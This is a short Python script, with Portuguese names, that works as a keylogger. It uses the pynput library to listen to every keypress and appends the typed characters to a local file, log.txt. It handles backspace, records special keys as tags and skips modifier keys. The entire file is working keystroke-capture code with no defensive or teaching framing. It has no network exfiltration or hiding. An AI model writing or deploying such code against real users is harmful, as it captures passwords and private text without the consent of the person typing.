from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_l,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}


def apagar_ultimo_caractere(caminho="log.txt"):
    try:
        with open(caminho, "r", encoding="utf-8") as f:
            conteudo = f.read()
        if conteudo:
            with open(caminho, "w", encoding="utf-8") as f:
                f.write(conteudo[:-1])
    except FileNotFoundError:
        pass


def on_press(key):
    try:
        char = key.char
        if char is not None:
            with open("log.txt", "a", encoding="utf-8") as f:
                f.write(char)
    except AttributeError:
        if key == keyboard.Key.backspace:
            apagar_ultimo_caractere("log.txt")
            return

        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.esc:
                f.write("[ESC]")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}] ")


if __name__ == "__main__":
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()